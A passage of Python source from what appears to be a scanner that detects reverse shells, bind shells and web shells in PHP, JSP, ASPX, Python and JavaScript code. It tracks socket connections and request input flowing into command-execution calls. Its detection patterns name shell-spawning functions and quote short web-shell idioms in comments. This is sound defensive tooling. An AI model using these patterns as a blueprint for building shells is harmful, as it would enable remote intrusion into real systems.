                apart[waits] = _connected(lang, each, text)[1]
            return apart[waits]

        ranked = sorted(((order.get(at.address(host := host_of(each)), 2), number, host) for number, each in enumerate(connects)))
        connects, hosts = [connects[number] for _rank, number, _host in ranked], [host for _rank, _number, host in ranked]
    tied, whole = _tied(held, text, connects, meter, path)
    if tied:
        given = [(*_connected(lang, each, text), each.start()) for each in tied]
        worst = _worst(host for _kind, host, _start in given)
        yield next(each for each in given if each[1] == worst)
        whole = whole or at.address(worst) == at.REAL
    if not whole:
        yield "unread", _worst(hosts) if hosts else _connected(lang, connects[0], text)[1], connects[0].start()


def _connected(lang: str, found: re.Match, text: str) -> tuple[str, str]:
    """`(kind, host)` of a connection of a program."""
    host = _named(next((group for group in found.groups() if group), ""), text)
    bound = re.search(r"net\.Listen|\baccept\s*\(|TCPServer|TcpListener", found.group()) is not None
    if lang in ("perl", "c", "swift") and not host and not bound:
        names = re.finditer(r"inet_aton\s*\(\s*([^)]+)\)|inet_addr\s*\(\s*([^)]+)\)|inet_pton\s*\([^,]+,\s*([^,]+),|[\"']((?:\d{1,3}\.){3}\d{1,3})", text)
        host = _worst(_named(next((group for group in name.groups() if group), ""), text) for name in itertools.islice(names, 50))
    host = host.strip("&\"' ")
    host = host.rpartition(":")[0] if re.fullmatch(r"[\w.-]*:\d+", host) else host
    if bound:  # one that listens on this machine only is named, any other is open to everybody
        return "bind", host if host and at.address(host) == at.LOCAL and host not in ("0.0.0.0", "0") and not host.isdigit() else ""
    return "reverse", host


# --- web shells ------------------------------------------------------------------------------------------------------------------

_PHP_INPUT = r"(?:\$_(?:GET|POST|REQUEST|COOKIE|FILES)\b|\$_SERVER\s*\[\s*[\"'](?:HTTP_|QUERY_STRING)|\$\{\s*[\"']_(?:GET|POST|REQUEST|COOKIE)|getallheaders\s*\(|apache_request_headers\s*\(|php://input|\$request\s*->\s*(?:(?:query|request|headers|cookies|attributes)\s*->\s*get|input|get|post|getParam)\s*\()"
_PHP_CALL = r"\b(?:system|exec|shell_exec|passthru|popen|proc_open|pcntl_exec|eval|assert|create_function|call_user_func(?:_array)?|array_map|array_filter|usort)\s*\("
_PHP_DIRECT = re.compile(rf"(?i)(?:{_PHP_CALL}(?P<args>[^;]{{0,300}}?)|`[^`]{{0,200}}?\$\{{?){_PHP_INPUT}|{_PHP_INPUT}\s*\[[^\]]*\]\s*\(\s*(?:@?\$_|\$)|"
                         rf"preg_replace\s*\(\s*[\"'](.)[^\n]{{0,200}}?\1\w{{0,8}}e\w{{0,8}}[\"']\s*,\s*{_PHP_INPUT}")
_PHP_VARIABLE = re.compile(rf"(?i)(\$\w+)\s*=\s*(?P<value>[^;=][^;]{{0,200}}?{_PHP_INPUT}[^;]{{0,200}});")
_PHP_SAFE = re.compile(r"(?i)escapeshellarg\s*\(|\bintval\s*\(|\(int\)|basename\s*\(|in_array\s*\(|count\s*\(|json_encode")
_PHP_LINE_COMMENT = re.compile(r"(?m)^[ \t]*(?://|#)[^\n]*")


def _blank(match: re.Match) -> str:
    return re.sub(r"[^\n]", " ", match.group())


def _without_comments(text: str, start: str, end: str, more: str = "") -> str:
    """The text with its comments blank. A start without an end is no comment, and is not looked for again and again."""
    last = text.rfind(end)
    if last < 0:
        return text
    pattern = rf"{re.escape(start)}.*?{re.escape(end)}" + (f"|{more}" if more else "")
    return re.sub(pattern, _blank, text[:last + len(end)], flags=re.DOTALL) + text[last + len(end):]


_PHP_METHOD = re.compile(r"(?:->|::)\s*$")
_PHP_DEFINED = re.compile(r"(?i)\bfunction\s+&?\s*(\w+)\s*\(")
_PHP_IMPORTED = re.compile(r"(?i)\buse\s+(?:function\s+)?([^;]{1,500});")
# a function whose name the page keeps as a text: `$m = "exec"; $x->$m($_GET["a"])`, `$x->run = "system"; ($x->run)($_GET["a"])`
_PHP_BY_NAME = re.compile(rf"(?i)(?:->|::)\s*\{{?\s*(\$\w+)\s*\}}?\s*\([^;]{{0,300}}?{_PHP_INPUT}|\(\s*\$\w+\s*->\s*(\w+)\s*\)\s*\([^;]{{0,300}}?{_PHP_INPUT}")
_PHP_NAMED = re.compile(r"(\$\w+|(?<=->)\w+)\s*=\s*[\"']")
_PHP_TAKES_A_FUNCTION = re.compile(r"(?i)\s*(?:call_user_func(?:_array)?|array_map|array_filter|usort)\s*\(\s*(?:\$\w+\s*,\s*)?[\"']\\*(\w+)[\"']\s*[,)]")
_PHP_HARMLESS = frozenset({"intval", "absint", "floatval", "strval", "boolval", "trim", "ltrim", "rtrim", "strtolower", "strtoupper", "mb_strtolower", "mb_strtoupper", "ucfirst", "ucwords", "strlen", "addslashes",
                           "stripslashes", "wp_unslash", "strip_tags", "htmlspecialchars", "htmlentities", "esc_html", "esc_attr", "esc_url", "esc_url_raw", "esc_sql", "sanitize_text_field", "sanitize_key",
                           "sanitize_email", "sanitize_title", "sanitize_file_name", "basename", "urlencode", "rawurlencode", "urldecode", "is_numeric", "is_string", "escapeshellarg", "json_decode", "nl2br"})


def _is_method(code: str, start: int) -> bool:
    """A function of an object or a class, `$x->exec(...)`, `Db::exec(...)`, which is not PHP's own: what it runs is not shown."""
    return code[start] != "`" and _PHP_METHOD.search(code[max(0, start - 60):start]) is not None


def _runs_nothing(code: str, start: int) -> bool:
    """A function that is named and only changes a value, unless the page says what it is."""
    named = _PHP_TAKES_A_FUNCTION.match(code, start)
    return named is not None and named.group(1).lower() in _PHP_HARMLESS and named.group(1).lower() not in _php_functions(code)


@functools.lru_cache(maxsize=2)
def _php_functions(code: str) -> frozenset[str]:
    """The names a page gives a function itself: `function trim(`, `use function a\\b as trim`."""
    held = {found.group(1).lower() for found in _PHP_DEFINED.finditer(code)}
    for found in _PHP_IMPORTED.finditer(code):
        held.update(word.lower() for word in re.findall(r"\w+", found.group(1)))
    return frozenset(held)


_METHODS = 20  # lines of one page with a method of such a name; the next one says that there are more


def _php_page(text: str, meter: Any = None, path: str | None = None) -> Iterator[tuple[str, str, int]]:
    if "<?" not in text and "$_" not in text and "$request" not in text:
        return
    code = _PHP_LINE_COMMENT.sub(_blank, _without_comments(text, "/*", "*/"))
    methods: set[int] = set()  # where the lines end whose method was given
    ended = -1

    def method_at(start: int) -> Iterator[tuple[str, str, int]]:
        nonlocal ended
        if start <= ended or len(methods) > _METHODS:
            return  # another one of the same line, or past the bound that was said
        ended = code.find("\n", start) % (len(code) + 1)  # the end of the text where no line ends behind it
        if ended not in methods:
            methods.add(ended)
            yield "method" if len(methods) <= _METHODS else "methods", "", start

    found, read = _PHP_DIRECT.search(code), 0
    while found is not None:
        if meter is not None:
            meter.tick(found.end() - read, path)
        read = found.start()
        method = _is_method(code, found.start())
        harmless = method or _runs_nothing(code, found.start())
        if method and not _PHP_SAFE.search(found.group()):
            yield from method_at(found.start())
        elif not harmless and not _PHP_SAFE.search(found.group()):
            yield "web", "", found.start()
            return
        found = _PHP_DIRECT.search(code, code.index("(", found.start()) + 1 if harmless else found.end())  # what such a call holds is read too
    texts = {found.group(1) for found in _PHP_NAMED.finditer(code)} if "->" in code or "::" in code else set()
    for found in _metered(_PHP_BY_NAME.finditer(code), meter, path) if texts else ():
        if (found.group(1) or found.group(2)) in texts:
            yield "web", "", found.start()
            return
    moved = re.search(r"move_uploaded_file\s*\([^,]{1,300},\s*(\$\w+)", code)
    if moved is not None and (shown := re.search(rf"\b(?:include|require)(?:_once)?\s*\(?\s*{re.escape(moved.group(1))}\b", code[moved.end():])) is not None:
        yield "web", "", moved.end() + shown.start()  # what somebody uploads is run
        return
    names: dict[str, int] = {}  # where each variable is first given what a visitor sends
    for found in _metered(_PHP_VARIABLE.finditer(code), meter, path):
        if not _PHP_SAFE.search(found.group("value")):
            names.setdefault(found.group(1).lower(), found.start())
    ended = -1
    for used in _metered(_PHP_USED.finditer(code), meter, path) if names else ():
        start = names.get((used.group("given") or used.group("quoted") or used.group("called")).lower())
        if start is not None and start < used.start() and _is_method(code, used.start()):
            yield from method_at(used.start())
        elif start is not None and start < used.start() and not _runs_nothing(code, used.start()):
            yield "web", "", used.start()
            return


_PHP_USED = re.compile(rf"(?i)(?:{_PHP_CALL}\s*(?:@?(?:base64_decode|str_rot13|gzinflate|trim|urldecode|stripslashes)\s*\(\s*)*[\"']?(?P<given>\$\w+)\b(?!\s*\[?[\"']?\w*[\"']?\]?\s*\.(?!\s*[\"'];[\"']))|"
                       r"`\s*(?P<quoted>\$\w+)\b|(?P<called>\$\w+)\s*\(\s*\$)")


_JSP_RUN = re.compile(r"(?:getRuntime\s*\(\s*\)\s*\.\s*exec|new\s+ProcessBuilder)\s*\(")
_JSP_INPUT = re.compile(r"request\s*\.\s*(?:getParameter|getHeader|getQueryString|getReader|getInputStream)|\$\{\s*param\.")
_ASPX_RUN = re.compile(r"(?i)Process\.Start|ProcessStartInfo|new\s+Process\b|\beval\s*\(\s*Request|WScript\.Shell|\bExecute(?:Global)?\s*\(?\s*Request")
_ASPX_INPUT = re.compile(r"(?i)Request\s*(?:\.\s*(?:Item|Form|QueryString|Headers|Params|Cookies)|\[|\()|\.Text\b")


def _server_page(lang: str, text: str) -> Iterator[tuple[str, str, int]]:
    code = _without_comments(_without_comments(text, "<%--", "--%>"), "/*", "*/")
    run, given = (_JSP_RUN, _JSP_INPUT) if lang == "jsp" else (_ASPX_RUN, _ASPX_INPUT)
    found = run.search(code)
    if found is not None and given.search(code) is not None:
        yield "web", "", found.start()
        return
    if lang == "jsp" and re.search(r"defineClass\s*\(", code) and given.search(code):
        yield "web", "", code.index("defineClass")


# --- Python ----------------------------------------------------------------------------------------------------------------------

_PY_RUNS = frozenset({"os.system", "os.popen", "subprocess.run", "subprocess.Popen", "subprocess.call", "subprocess.check_call",
                      "subprocess.check_output", "subprocess.getoutput", "subprocess.getstatusoutput", "pty.spawn", "os.execl", "os.execle",
                      "os.execlp", "os.execv", "os.execve", "os.execvp", "os.execvpe", "os.spawnl", "os.spawnv", "asyncio.create_subprocess_shell",
                      "asyncio.create_subprocess_exec", "commands.getoutput", "popen2.popen3"})
_PY_SHELL_LINE = frozenset({"os.system", "os.popen", "subprocess.getoutput", "subprocess.getstatusoutput", "asyncio.create_subprocess_shell",
                            "commands.getoutput"})
_PY_CONNECT = ("connect", "connect_ex", "create_connection", "open_connection")
_PY_RECEIVES = ("recv", "recvfrom", "makefile", "readline", "read_until", "readuntil", "recv_string")
_PY_KEEPS = frozenset({"decode", "strip", "rstrip", "lstrip", "split", "get", "replace", "lower", "read", "pop", "format", "removeprefix", "group", "partition"})
_PY_PASSES = frozenset({"str", "bytes", "shlex.split", "json.loads", "base64.b64decode", "b64decode", "urllib.parse.unquote", "unquote", "list", "loads",
                        "bytes.decode", "codecs.decode", "zlib.decompress", "pickle.loads", "urllib.parse.urlparse", "urlparse", "urllib.parse.parse_qs", "parse_qs", "urllib.parse.unquote_plus", "dict",
                        "cgi.parse_header", "urlsplit", "urllib.parse.urlsplit"})
_PY_REQUEST = re.compile(r"^self\.(?:path|rfile)\b|(?:^|\.)request\.(?:args|form|values|get_json|json|data|headers|cookies|GET|POST|query_params|body)\b")


def _arguments(call: Any) -> list[Any]:
    held = call.child_by_field_name("arguments")
    return [kid for kid in held.named_children if kid.type != "comment"] if held is not None else []


def _aliases(root: Any) -> dict[str, str]:
    """The names the imports of a program bind: `import socket as s`, `from os import dup2`."""
    names: dict[str, str] = {}
    for node in textparse.walk(root):
        if node.type == "import_statement":
            for kid in node.named_children:
                if kid.type == "aliased_import":
                    names[textread.text(kid.child_by_field_name("alias"))] = textread.text(kid.child_by_field_name("name"))
        elif node.type == "import_from_statement":
            module = textread.text(node.child_by_field_name("module_name"))
            for kid in node.children_by_field_name("name"):
                if kid.type == "aliased_import":
                    names[textread.text(kid.child_by_field_name("alias"))] = f"{module}.{textread.text(kid.child_by_field_name('name'))}"
                else:
                    names[textread.text(kid)] = f"{module}.{textread.text(kid)}"
            if any(kid.type == "wildcard_import" for kid in node.children):
                names["*" + module] = module
    return names


def _python(root: Any) -> Iterator[tuple[str, str, int]]:
    """`(kind, host, row)` of a Python program."""
    aliases = _aliases(root)
    stars = [name[1:] for name in aliases if name.startswith("*")]
    calls: list[tuple[str, Any]] = []
    assigned: dict[str, Any] = {}
    pairs: list[tuple[str, Any]] = []
    framed: list[tuple[str, Any]] = []
    for node in textparse.walk(root):
        if node.type == "call":
            function = node.child_by_field_name("function")
            name = textread.py_dotted(function, aliases) or ("." + textread.text(function.child_by_field_name("attribute"))
                                                             if function is not None and function.type == "attribute" else "")
            if "." not in name and stars:
                name = next((f"{module}.{name}" for module in stars if f"{module}.{name}" in _PY_RUNS or name == "dup2"), name)
            calls.append((name, node))
        elif node.type in ("assignment", "named_expression"):
            left = node.child_by_field_name("left") or node.child_by_field_name("name")
            right = node.child_by_field_name("right") or node.child_by_field_name("value")
            if left is not None and right is not None:
                pairs.append((textread.text(left), right))
                assigned.setdefault(textread.text(left), right)
        elif node.type == "for_statement":
            pairs.append((textread.text(node.child_by_field_name("left")), node.child_by_field_name("right")))
            if any(kid.type == "async" for kid in node.children) and re.fullmatch(r"(?:self\.)?_?(?:ws|web_?socket|sock(?:et)?|conn(?:ection)?|client)",
                                                                                 textread.text(node.child_by_field_name("right"))) and re.search(r"websockets?\b", " ".join(aliases.values()) + textread.text(root)[:4000]):
                framed.append((textread.text(node.child_by_field_name("left")), node.child_by_field_name("right")))  # `async for message in socket`

    def value(node: Any, depth: int = 0) -> str:
        text = textread.py_string(node)
        if text is not None:
            return text
        raw = textread.text(node)
        if node.type == "identifier" and raw in assigned and depth < 5:
            return value(assigned[raw], depth + 1)
        found = re.search(r"(?:getenv|environ\.get|\.get)\(\s*[\"'][^\"']*[\"']\s*,\s*[\"']([^\"']+)[\"']", raw)
        return found.group(1) if found else f"${raw}"

    ends: list[tuple[str, str, int]] = []
    owners: list[str] = []  # the name of the connection of each end

    def end(kind: str, host: str, node: Any) -> None:
        ends.append((kind, host, node.start_point[0]))
        owners.append(_owner(node))

    for name, node in calls:
        last, given = name.rpartition(".")[2], _arguments(node)
        if last in _PY_CONNECT and given:
            first = given[0]
            if first.type == "identifier" and textread.text(first) in assigned:
                first = assigned[textread.text(first)]
            if first.type == "tuple" and len(first.named_children) == 2:
                end("reverse", value(first.named_children[0]), node)
            elif last in ("open_connection", "create_connection") and len(given) > 1:
                end("reverse", value(first), node)
            elif first.type == "tuple" or "socket" in " ".join(aliases.values()) or name.startswith("."):
                end("reverse", f"${textread.text(first)}", node)
        elif last == "bind" and given and given[0].type == "tuple" and given[0].named_children:
            host = value(given[0].named_children[0])
            if at.address(host) != at.LOCAL or host in ("", "0.0.0.0", "::"):
                end("bind", "", node)
        elif last in ("start_server",) and len(given) > 1:
            host = value(given[1])
            if host in ("", "0.0.0.0", "::"):
                end("bind", "", node)
        elif name.endswith("telnetlib.Telnet") and given:
            end("reverse", value(given[0]), node)

    # What came over the connection, through the names it is given to. A command counts when the whole of it came from there: a
    # program that puts a value it was sent into a command of its own may have a fault, but it gives nobody a shell.
    held: set[tuple[int, str]] = set()  # `(function the name lives in, name)`; 0 is the module, and an attribute of `self`
    homes: dict[int, tuple[int, ...]] = {}

    def home(node: Any) -> tuple[int, ...]:
        """The functions a node stands in, the innermost first, and the module."""
        found, above = [], node
        while above is not None:
            if above.type == "function_definition":
                found.append(above.id)
            above = above.parent
        return (*found, 0)

    def is_held(node: Any, raw: str) -> bool:
        if not any(name == raw for _scope, name in held):
            return False
        if node.id not in homes:
            homes[node.id] = home(node)
        return any((scope, raw) in held for scope in homes[node.id])

    def keep(node: Any, name: str) -> None:
        held.add((0 if "." in name else home(node)[0], name))

    functions = {textread.text(node.child_by_field_name("name")): node for node in textparse.walk(root) if node.type == "function_definition"}
    connected: dict[str, set[int]] = {}  # a name -> the ends its value goes back to
    for index, owner in enumerate(owners):
        if owner:
            connected.setdefault(owner, set()).add(index)

    def goes_back(node: Any) -> set[int]:
        """The connections an expression names."""
        if not connected or node.end_byte - node.start_byte > 400:
            return set()
        return {index for name in _PY_NAME.findall(textread.text(node)) for part in _owners(name) for index in connected.get(part, ())}

    returned = [(name, node) for name, function in functions.items() for node in textparse.walk(function) if node.type == "return_statement"] if connected else []
    passed = [(given, parameter) for name, node in calls if (function := functions.get(name.rpartition(".")[2])) is not None
              for given, parameter in zip(_arguments(node), _parameters(function), strict=False)] if connected else []
    for _round in range(4 if connected else 0):
        size = sum(map(len, connected.values()))
        for left, right in pairs:
            if len(left) < 100 and (held_by := goes_back(right)):
                for part in left.split(","):
                    connected.setdefault(part.strip(" ()*"), set()).update(held_by)
        for given, parameter in passed:
            if held_by := goes_back(given):
                connected.setdefault(parameter, set()).update(held_by)
        for name, given in returned:  # `return s`: the name of the function stands for its connection
            if held_by := goes_back(given):
                connected.setdefault(name, set()).update(held_by)
        if sum(map(len, connected.values())) == size:
            break

    def whole(node: Any, words: re.Pattern | None, depth: int = 0) -> bool:
        if node is None or depth > 12:
            return False
        kind, raw = node.type, textread.text(node)
        if kind in ("identifier", "attribute") and is_held(node, raw) or words is not None and kind == "attribute" and words.search(raw):
            return True
        deeper = depth + 1
        if kind == "attribute":
            return whole(node.child_by_field_name("object"), words, deeper) and textread.text(node.child_by_field_name("attribute")) in ("text", "body", "data", "query", "path", "content", "cmd", "command", "code", "script", "shell")
        if kind in ("parenthesized_expression", "await", "boolean_operator", "conditional_expression"):
            return any(whole(kid, words, deeper) for kid in node.named_children)
        if kind == "subscript":
            return whole(node.child_by_field_name("value"), words, deeper)
        if kind == "string":  # an f-string that is nothing but the value
            parts = [kid for kid in node.children if kid.type not in ("string_start", "string_end")]
            return len(parts) == 1 and parts[0].type == "interpolation" and any(whole(kid, words, deeper) for kid in parts[0].named_children)
        if kind == "binary_operator":  # `cmd + " 2>&1"`, `data += part`
            return whole(node.child_by_field_name("left"), words, deeper)
        if kind == "call":
            function, given = node.child_by_field_name("function"), _arguments(node)
            if function is not None and function.type == "attribute":
                method = textread.text(function.child_by_field_name("attribute"))
                if words is None and method in _PY_RECEIVES and "stdin" not in textread.text(function):
                    return True
                if words is None and method == "read" and goes_back(function.child_by_field_name("object")):
                    return True
                if method in _PY_KEEPS and whole(function.child_by_field_name("object"), words, deeper):
                    return True
            name = textread.py_dotted(function, aliases) or ""
            return name in _PY_PASSES and bool(given) and whole(given[0], words, deeper)
        return False

    def is_command(node: Any, words: re.Pattern | None, line: bool) -> bool:
        if node.type == "identifier" and textread.text(node) in assigned and not is_held(node, textread.text(node)):
            node = assigned[textread.text(node)]
        if node.type in ("list", "tuple"):
            kids = node.named_children
            if kids and _is_shell(value(kids[0])):
                return any(re.fullmatch(r"-\w*c|/[cCkK]|-Command", value(flag)) and whole(kid, words) for flag, kid in itertools.pairwise(kids[1:]))
            return bool(kids) and all(whole(kid.named_children[0] if kid.type == "list_splat" else kid, words) for kid in kids)
        return whole(node, words) if line or node.type != "string" else False

    ran: list[Any] = []  # the call that runs what was received

    def flows(words: re.Pattern | None) -> int | None:
        held.clear()
        if words is not None:
            for name, right in framed:
                keep(right, name)
            for function in functions.values():  # what a web framework hands to a function it calls for an address
                held.update((function.id, name) for name in _of_request(function))
        for _round in range(5):
            before = len(held)
            for left, right in pairs:
                if whole(right, words):
                    for part in left.split(","):
                        keep(right, part.strip(" ()*"))
            for name, node in calls:  # a value given to a function of the same file
                function = functions.get(name.rpartition(".")[2])
                if function is None:
                    continue
                for given, parameter in zip(_arguments(node), _parameters(function), strict=False):
                    if whole(given, words):
                        held.add((function.id, parameter))
            if len(held) == before:
                break
        for name, node in calls:
            given = _arguments(node)
            if name in _PY_RUNS and given:
                line = name in _PY_SHELL_LINE or any(re.fullmatch(r"shell\s*=\s*True", textread.text(kid)) for kid in given)
                if is_command(given[0], words, line) or name in ("asyncio.create_subprocess_exec",) and _is_shell(value(given[0])) and any(
                        whole(kid, words) for kid in given[1:]):
                    ran.append(node)
                    return node.start_point[0]
        return None

    interpreters = []
    for name, node in calls:
        given = _arguments(node)
        if name in _PY_RUNS and given:
            first = given[0]
            if first.type == "identifier" and textread.text(first) in assigned:
                first = assigned[textread.text(first)]
            program = value(first.named_children[0]) if first.type in ("list", "tuple") and first.named_children else value(first)
            if _is_shell(program):
                interpreters.append((name, node))
    if ends:
        # the shell whose descriptors, input or output are the connection
        tied: set[int] = set()
        for name, node in calls if interpreters else ():
            if name.rpartition(".")[2] in ("dup2", "dup"):
                tied |= {index for given in _arguments(node) for index in goes_back(given)}
        for _name, node in interpreters:
            for given in node.child_by_field_name("arguments").named_children:
                if given.type == "keyword_argument" and re.fullmatch(r"std(?:in|out|err)", textread.text(given.child_by_field_name("name"))):
                    tied |= goes_back(given.child_by_field_name("value"))
        run = flows(None) if not tied else None
        if not tied and run is None and interpreters and any(
                name.endswith("stdin.write") and _arguments(node) and whole(_arguments(node)[0], None) for name, node in calls):
            run = -1  # what is received is written into a shell that is open
        if tied or run is not None:
            among = [ends[index] for index in sorted(tied)] or [each for each in ends if each[0] == "reverse"] or ends
            worst = _worst(host for _kind, host, _row in among)
            kind, host, row = next(each for each in among if each[1] == worst)
            yield kind, host, row if run in (None, -1) else run
            return
    run = flows(_PY_REQUEST)
    if run is not None:
        yield "web", "", run


_PY_NAME = re.compile(r"[A-Za-z_][\w.]*")
_ROUTE = re.compile(r"\.\s*(?:get|post|put|patch|delete|head|options|api_route|route|websocket)\s*\(")


def _owner(call: Any) -> str:
    """The name of the connection a call opens: `s` in `s.connect(...)` and in `s = socket.create_connection(...)`."""
    function = call.child_by_field_name("function")
    if function.type == "attribute" and textread.text(function.child_by_field_name("attribute")) in ("connect", "connect_ex", "bind"):
        return textread.text(function.child_by_field_name("object"))
    above = call.parent
    while above is not None and above.type in ("await", "parenthesized_expression", "call", "argument_list", "attribute"):
        above = above.parent
    if above is not None and above.type in ("assignment", "named_expression"):
        return textread.text(above.child_by_field_name("left") or above.child_by_field_name("name")).split(",")[0].strip(" ()")
    if above is not None and above.type in ("as_pattern", "with_item"):
        return textread.text(above).rpartition(" as ")[2].strip(" ()")
    return ""


def _owners(name: str) -> Iterator[str]:
    """`self.sock.fileno` names `self.sock.fileno`, `self.sock` and `self`."""
    while name:
        yield name
        name = name.rpartition(".")[0]


def _parameters(function: Any) -> list[str]:
    names = [re.split(r"[:=]", textread.text(kid))[0].strip() for kid in function.child_by_field_name("parameters").named_children]
    return names[1:] if names[:1] in (["self"], ["cls"]) else names


def _of_request(function: Any) -> Iterator[str]:
    """The parameters of a function that a web framework fills from the address or the body of a request (FastAPI, a Flask route)."""
    above = function.parent
    if above is None or above.type != "decorated_definition":
        return
    routes = [textread.text(kid) for kid in above.children if kid.type == "decorator" and _ROUTE.search(textread.text(kid)) is not None]
    if routes:
        for kid in function.child_by_field_name("parameters").named_children:
            raw = textread.text(kid)
            name = re.split(r"[:=]", raw)[0].strip()
            if not re.search(r":\s*(?:int|float|bool|UUID|date\w*)\b|\bDepends\(|\bBackgroundTasks\b", raw) and name not in ("self", "request", "req", "db", "session", "response"):
                yield name


# --- JavaScript ------------------------------------------------------------------------------------------------------------------

_JS_CONNECT = re.compile(r"(?:\bnet|\btls|require\(\s*[\"'`](?:node:)?(?:net|tls)[\"'`]\s*\))\s*\.\s*(?:connect|createConnection)\s*\(\s*(?=(.{0,200}))|"
                         r"\.\s*connect\s*\(\s*(?=(.{0,200}))", re.DOTALL)
_JS_NET = re.compile(r"[\"'`](?:node:)?(?:net|tls)[\"'`]|\bnet\.|process\.binding")
_JS_SPAWN = re.compile(rf"\b(?:spawn|exec|execFile|execSync|spawnSync|fork)\s*\(\s*(?:{_SH}|process\.platform|process\.env\.(?:SHELL|COMSPEC)|\w+\s*[,)])")
_JS_SOCKET = re.compile(r"(\w+)\s*=\s*(?:await\s+)?(?:new\s+)?(?:\w+\.|require\([^)]*\)\s*\.\s*)?(?:Socket|TLSSocket|connect|createConnection)\s*\(|"
                        r"createServer\s*\(\s*(?:\{[^}]*\}\s*,\s*)?(?:async\s*)?(?:function\s*\w*\s*)?\(?\s*(\w+)")
_JS_DATA = re.compile(r"(?:\.(?:on|once|addEventListener)\s*\(\s*[\"'`](?:data|message|line)[\"'`]\s*,|\.onmessage\s*=)\s*(?:async\s*)?(?:function\s*\w*\s*)?\(?\s*\{?\s*(\w+)")
_JS_WEB = re.compile(r"(?:(?<![.\w])|\b(?:child_process|childProcess|cp)\.)(?:exec|execSync|eval)\s*\(\s*(?:String\()?(?:`\$\{)?\s*(?:\w*[rR]eq(?:uest)?|ctx)\s*\.\s*(?:query|body|params|headers|cookies)\b(?![^)`]*`\s*[^,)\s])")
_JS_WEB_NAMED = re.compile(r"(?:const|let|var)\s+(?:\{\s*(\w+)[^}]*\}|(\w+))\s*=\s*(?:\w*[rR]eq(?:uest)?|ctx)\s*\.\s*(?:query|body|params|headers|cookies)\b")
_JS_LINE_COMMENT = re.compile(r"(?<![:\"'`\w/])//[^\n]*")


# a server or a client of web sockets, and a text put together from the pieces of a request
_JS_WEBSOCKET = re.compile(r"(?:require\(\s*|from\s+|import\s+)[\"'`](?:ws|socket\.io(?:-client)?|websocket|isomorphic-ws)[\"'`]|\bnew\s+(?:WebSocket(?:Server)?|WebSocket\.Server)\s*\(|\bDeno\.upgradeWebSocket")
_JS_CALLER = re.compile(r"\bnew\s+WebSocket\s*\(\s*([^,)]+)")
_JS_PIECES = re.compile(r"\.on\s*\(\s*[\"'`]data[\"'`]\s*,\s*(?:async\s*)?(?:function\s*\w*\s*)?\(?\s*(\w+)\s*\)?\s*(?:=>)?\s*[({]?\s*(\w+)\s*\+=\s*(?:String\(\s*)?\1\b")


# a command made of one name and nothing else: `exec(line)`, `exec(line.toString().trim())`, `spawn("sh", ["-c", line])`
_JS_GIVEN = r"(?:String\(|`\$\{)?\s*(\w+)(?:\.data)?(?:\.toString\([^)]*\)|\.trim\(\))*\s*"
_JS_RUNS = re.compile(rf"(?:(?<![.\w])|\b(?:child_process|childProcess|cp)\.|child_process[\"'`]\s*\)\.)(?:exec|execSync|eval)\s*\(\s*{_JS_GIVEN}[,)}}]|"
                      rf"\bspawn(?:Sync)?\s*\(\s*(?:{_SH})[\"'`]\s*,\s*\[\s*[\"'`][-/]\w+[\"'`]\s*,\s*{_JS_GIVEN}")
_JS_RENAMED = re.compile(r"(?:const|let|var)\s+(\w+)\s*=\s*(?:String\()?(\w+)\b")


def _js_runs(name: str, code: str) -> bool:
    """Whether the text a handler is given is run as a command."""
    ran = {one or other for one, other in _JS_RUNS.findall(code)}
    return name in ran or bool(ran) and any(given == name and new in ran for new, given in _JS_RENAMED.findall(code))


def _javascript(text: str, meter: Any = None, path: str | None = None) -> Iterator[tuple[str, str, int]]:
    """`(kind, host, offset)` of a JavaScript program."""
    code = _JS_LINE_COMMENT.sub(_blank, _without_comments(text, "/*", "*/"))
    if _JS_NET.search(code):
        spawned = _JS_SPAWN.search(code)
        sockets = {name for found in _JS_SOCKET.finditer(code) for name in found.groups() if name} | {"this"}
        joined = {next(filter(None, found.groups())) for found in _JS_JOINED.finditer(code)} & sockets if spawned is not None else set()
        handled = {data.group(1) for data in _metered(_JS_DATA.finditer(code), meter, path, 1500) if _js_runs(data.group(1), code[data.end():data.end() + 1500])}
        if joined or handled:
            ends = []
            for connect in itertools.islice(_JS_CONNECT.finditer(code), 200):
                before = re.search(r"(\w+)\s*=\s*(?:await\s+)?$|(\w+)$", code[max(0, connect.start() - 80):connect.start()])
                name = next(filter(None, before.groups()), "") if before is not None else ""
                ends.append((name in joined, _js_host(next(group for group in connect.groups() if group is not None), code), connect.start()))
            ends = [end for end in ends if end[0]] or ends
            if ends:
                worst = _worst(host for _own, host, _start in ends)
                yield "reverse", worst, next(start for _own, host, start in ends if host == worst)
                return
            served = re.search(r"createServer\s*\(", code)
            if served is not None and not re.search(r"listen\s*\([^)]*(?:127\.0\.0\.1|localhost)", code):
                yield "bind", "", served.start()
                return
    web = _JS_WEB.search(code)
    if web is None and (named := _JS_WEB_NAMED.search(code)) is not None:
        web = named if _js_runs(named.group(1) or named.group(2), code[named.end():named.end() + 1500]) else None
    if web is None and re.search(r"[\"'`](?:node:)?https?[\"'`]", code):
        web = next((pieces for pieces in _metered(_JS_PIECES.finditer(code), meter, path, 1500) if _js_runs(pieces.group(2), code[pieces.end():pieces.end() + 1500])), None)
    if web is None and _JS_WEBSOCKET.search(code):
        given = next((data for data in _metered(_JS_DATA.finditer(code), meter, path, 1500) if _js_runs(data.group(1), code[data.end():data.end() + 1500])), None)
        if given is not None:
            caller = _JS_CALLER.search(code)
            if caller is None:
                web = given
            else:
                host = re.sub(r"^\w+://", "", _named(caller.group(1), code).strip("\"'`"))
                yield "reverse", re.split(r"[/:?]", host)[0], given.start()
                return
    if web is not None:
        yield "web", "", web.start()


_JS_JOINED = re.compile(r"\b(\w+)\s*\.\s*pipe\s*\(\s*[\w.]+\.stdin\b|\.(?:stdout|stderr)\s*\.\s*pipe\s*\(\s*(\w+)\b|stdio\s*:\s*\[\s*(\w+)\b")


def _js_host(arguments: str, code: str) -> str:
    named = re.search(r"host(?:name)?\s*:\s*([^,}\s]+)", arguments[:200])
    if named is not None:
        return _named(named.group(1), code)
    parts = re.split(r"\s*,\s*", arguments.split(")")[0])
    return _named(parts[1], code) if len(parts) > 1 else ""


# --- the package -----------------------------------------------------------------------------------------------------------------

def _in_language(place: at.Place, lang: str, text: str, meter: Any) -> Iterator[tuple[str, str, int]]:
    if lang == "python":
        root = place.source.root if place.source is not None and place.lang == "python" else textparse.parse("python", text, place.path, meter)
        yield from _python(root)
        return
    ends: list[int] | None = None
    for kind, host, offset in _javascript(text, meter, place.path) if lang == "javascript" else _foreign(lang, text, meter, place.path):
        if ends is None:
            ends = [found.start() for found in re.finditer("\n", text)]
        yield kind, host, bisect.bisect_left(ends, offset)


